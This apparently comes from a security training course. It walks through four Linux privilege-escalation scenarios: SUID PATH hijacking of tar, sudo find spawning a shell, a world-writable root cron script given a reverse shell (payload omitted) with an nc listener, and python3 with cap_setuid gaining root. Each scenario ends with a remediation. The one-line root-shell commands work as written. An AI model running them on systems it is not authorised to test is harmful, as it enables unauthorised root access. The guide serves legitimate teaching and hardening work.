# Linux Privilege Escalation Scenarios (Scenarios 13–16)

**Difficulty**: Intermediate  
**Prerequisites**: [Linux PrivEsc](../07-privesc/02-linux-privesc.md), [Linux Fundamentals](../02-linux/01-linux-fundamentals.md)  
**Estimated Study Time**: 3 hours  

---

## Scenario 13: SUID Binary Exploitation with Environment Path Hijacking
* **Scenario Context**: Low-privileged user shell on Ubuntu server.
* **Reconnaissance & Identification**:
  ```bash
  find / -perm -u=s -type f 2>/dev/null
  # Found custom binary: /usr/local/bin/backup_service
  strings /usr/local/bin/backup_service
  # Revealed system call: system("tar -czf /tmp/backup.tar.gz /var/www")
  ```
* **Attack Chain**:
  1. Binary calls `tar` without an absolute path (`/bin/tar`).
  2. Create malicious `tar` script in `/tmp`:
     ```bash
     echo '/bin/bash -p' > /tmp/tar
     chmod +x /tmp/tar
     ```
  3. Prepend `/tmp` to `PATH`:
     ```bash
     export PATH=/tmp:$PATH
     ```
  4. Run `/usr/local/bin/backup_service` -> Instant root shell!
* **Remediation**: Always use absolute paths in SUID binaries (`/bin/tar`); avoid SUID binaries where possible.

---

## Scenario 14: Sudo Wildcard Abuse with GTFOBins
* **Scenario Context**: Low-priv user runs `sudo -l`.
* **Reconnaissance & Identification**:
  ```bash
  sudo -l
  # User may run: (ALL) NOPASSWD: /usr/bin/find
  ```
* **Attack Chain**:
  1. Check GTFOBins for `find` sudo exploitation.
  2. Execute root shell:
     ```bash
     sudo find . -exec /bin/sh \; -quit
     ```
* **Remediation**: Restrict sudo commands to specific non-interactive scripts; avoid granting sudo over general utilities.

---

## Scenario 15: Writable Cron Job Script Execution
* **Scenario Context**: Investigating scheduled tasks on Debian server.
* **Reconnaissance & Identification**:
  ```bash
  cat /etc/crontab
  # * * * * * root /opt/maintenance/cleanup.sh
  ls -la /opt/maintenance/cleanup.sh
  # -rwxrwxrwx 1 root root 120 Jan 15 10:00 /opt/maintenance/cleanup.sh (World-Writable!)
  ```
* **Attack Chain**:
  1. Append reverse shell command to script:
     ```bash
     echo "[REVERSE-SHELL PAYLOAD OMITTED]" >> /opt/maintenance/cleanup.sh
     ```
  2. Start listener on Kali (`nc -lvnp 4444`).
  3. Wait 60 seconds for cron to trigger under root.
* **Remediation**: Restrict file permissions (`chmod 700 /opt/maintenance/cleanup.sh`).

---

## Scenario 16: Linux Capabilities Abuse (`cap_setuid`)
* **Scenario Context**: Enumerating system capabilities.
* **Reconnaissance & Identification**:
  ```bash
  getcap -r / 2>/dev/null
  # /usr/bin/python3.10 = cap_setuid+ep
  ```
* **Attack Chain**:
  1. The `cap_setuid` capability allows the binary to set arbitrary process UIDs.
  2. Execute Python command setting UID to 0:
     ```bash
     python3.10 -c 'import os; os.setuid(0); os.system("/bin/bash")'
     ```
  3. Immediate root shell confirmed via `id`.
* **Remediation**: Audit capabilities using `getcap`; remove unnecessary capabilities with `setcap -r`.
